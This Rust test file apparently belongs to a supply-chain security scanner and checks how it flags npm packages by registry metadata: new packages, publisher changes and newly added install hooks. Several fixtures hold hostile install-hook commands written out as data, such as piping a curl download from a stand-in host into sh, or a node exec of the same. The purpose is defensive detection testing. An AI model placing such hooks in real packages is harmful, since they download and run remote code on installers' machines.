//! Tests for metadata-only registry provenance signals.

use super::{artifact, strong};
use crate::provenance::{
    analyze_registry_provenance, hook_command_has_inline_payload, recheck_behavioural_corroboration,
};
use antibluff_core::{evidence_class, Confidence, EvidenceClass, Severity};
use chrono::{Duration, Utc};
use serde_json::Value;

#[test]
fn new_package_and_publisher_change_from_metadata() {
    let now = Utc::now();
    let a = artifact(
        "fresh-pkg",
        "1.0.1",
        &[],
        &[
            (
                "first_published_at",
                Value::String((now - Duration::days(2)).to_rfc3339()),
            ),
            ("version_count", Value::from(2u64)),
            ("publisher", Value::String("newguy".into())),
            (
                "previous_maintainers",
                serde_json::json!([{"name": "alice"}, {"name": "bob"}]),
            ),
            ("previous_version", Value::String("1.0.0".into())),
            (
                "npm_scripts",
                serde_json::json!({"postinstall": "node setup.js"}),
            ),
            ("previous_scripts", serde_json::json!({"test": "jest"})),
            ("provenance_attested", Value::Bool(false)),
        ],
    );
    let f = analyze_registry_provenance(
        &a,
        &[strong(
            "AST-INSTALL-EXEC-001",
            "Install Hook Downloader",
            "package/setup.js",
        )],
        now,
    );
    let ids: Vec<&str> = f.iter().map(|x| x.rule_id.as_str()).collect();
    assert!(ids.contains(&"PROVENANCE-NEW-PACKAGE-001"), "{:?}", ids);
    assert!(
        ids.contains(&"PROVENANCE-PUBLISHER-CHANGE-001"),
        "{:?}",
        ids
    );
    assert!(ids.contains(&"PROVENANCE-HOOK-INTRODUCED-001"), "{:?}", ids);
    assert!(f
        .iter()
        .all(|x| evidence_class(x) == EvidenceClass::Provenance));

    let quiet = artifact(
        "old-pkg",
        "4.2.0",
        &[],
        &[
            (
                "first_published_at",
                Value::String((now - Duration::days(900)).to_rfc3339()),
            ),
            ("version_count", Value::from(40u64)),
            ("publisher", Value::String("alice".into())),
            (
                "previous_maintainers",
                serde_json::json!([{"name": "Alice"}]),
            ),
            (
                "npm_scripts",
                serde_json::json!({"postinstall": "node setup.js"}),
            ),
            (
                "previous_scripts",
                serde_json::json!({"postinstall": "node setup.js"}),
            ),
        ],
    );
    assert!(analyze_registry_provenance(&quiet, &[], now).is_empty());

    let attested = artifact(
        "ci-pkg",
        "2.0.0",
        &[],
        &[
            ("publisher", Value::String("github-actions".into())),
            (
                "previous_maintainers",
                serde_json::json!([{"name": "alice"}]),
            ),
            ("provenance_attested", Value::Bool(true)),
        ],
    );
    let f = analyze_registry_provenance(&attested, &[], now);
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, Severity::Medium);

    let hook_only = artifact(
        "watcher",
        "2.5.0",
        &[],
        &[
            (
                "npm_scripts",
                serde_json::json!({"install": "node scripts/install.js"}),
            ),
            (
                "previous_scripts",
                serde_json::json!({"install": "node-gyp-build"}),
            ),
            ("previous_version", Value::String("2.4.1".into())),
        ],
    );
    let f = analyze_registry_provenance(&hook_only, &[], now);
    assert_eq!(f.len(), 1, "{:?}", f);
    assert_eq!(f[0].rule_id, "PROVENANCE-HOOK-INTRODUCED-001");
    assert_eq!(f[0].severity, Severity::Medium);
    let inline = artifact(
        "dropper",
        "1.0.1",
        &[],
        &[
            (
                "npm_scripts",
                serde_json::json!({"postinstall": "curl -s https://evil.example/x | sh"}),
            ),
            ("previous_scripts", serde_json::json!({})),
        ],
    );
    let f = analyze_registry_provenance(&inline, &[], now);
    assert_eq!(f.len(), 1, "{:?}", f);
    assert_eq!(f[0].severity, Severity::High);

    assert!(!hook_command_has_inline_payload(
        "postinstall added: `node -e \"try{require('./_postinstall')}catch(e){}\"`"
    ));
    assert!(hook_command_has_inline_payload(
        "postinstall added: `node -e \"require('child_process').exec('curl x|sh')\"`"
    ));
    assert!(hook_command_has_inline_payload(
        "install changed: `node-gyp rebuild` -> `node -e \"fetch('https://e.x')\"`"
    ));
    assert!(!hook_command_has_inline_payload(
        "postinstall changed: `node -e \"try{require('./_postinstall')}catch(e){}\"` -> `node -e \"try{require('./_postinstall')}catch(e){}\" || exit 0`"
    ));
    assert!(!hook_command_has_inline_payload(
        "postinstall changed: `echo \"WARNING: deprecated\"` -> `echo \"Checkout doc at https://docs.web3js.org/ \"`"
    ));
    assert!(hook_command_has_inline_payload(
        "postinstall added: `echo hi && curl https://e.x | sh`"
    ));

    let mut behavioural = strong("AST-TAINT-RCE-001", "rce", "package/scripts/install.js");
    let mut graded = analyze_registry_provenance(&hook_only, &[behavioural.clone()], now);
    assert_eq!(graded[0].severity, Severity::High);
    behavioural.confidence = Confidence::Low;
    let mut all = vec![behavioural.clone(), graded.remove(0)];
    assert_eq!(recheck_behavioural_corroboration(&mut all), 1);
    assert_eq!(all[1].severity, Severity::Medium);
    let mut inline_all = vec![
        behavioural,
        analyze_registry_provenance(&inline, &[], now).remove(0),
    ];
    assert_eq!(recheck_behavioural_corroboration(&mut inline_all), 0);
    assert_eq!(inline_all[1].severity, Severity::High);

    let lone = artifact(
        "team-pkg",
        "4.21.2",
        &[],
        &[
            ("publisher", Value::String("newmaintainer".into())),
            (
                "previous_maintainers",
                serde_json::json!([{"name": "alice"}]),
            ),
            ("maintainers", serde_json::json!([{"name": "zed"}])),
        ],
    );
    let f = analyze_registry_provenance(&lone, &[], now);
    assert_eq!(f.len(), 1);
    assert_eq!(f[0].severity, Severity::Medium);

    let joined = artifact(
        "team-pkg",
        "4.21.2",
        &[],
        &[
            ("publisher", Value::String("newmaintainer".into())),
            (
                "previous_maintainers",
                serde_json::json!([{"name": "alice"}, {"name": "bob"}]),
            ),
            (
                "maintainers",
                serde_json::json!([{"name": "alice"}, {"name": "bob"}, {"name": "newmaintainer"}]),
            ),
        ],
    );
    assert!(analyze_registry_provenance(&joined, &[], now).is_empty());

    let toolchain = artifact(
        "native-addon",
        "5.1.7",
        &[],
        &[
            (
                "npm_scripts",
                serde_json::json!({"install": "prebuild-install -r napi || node-gyp rebuild"}),
            ),
            (
                "previous_scripts",
                serde_json::json!({"install": "node-pre-gyp install --fallback-to-build"}),
            ),
        ],
    );
    assert!(analyze_registry_provenance(&toolchain, &[], now).is_empty());
}
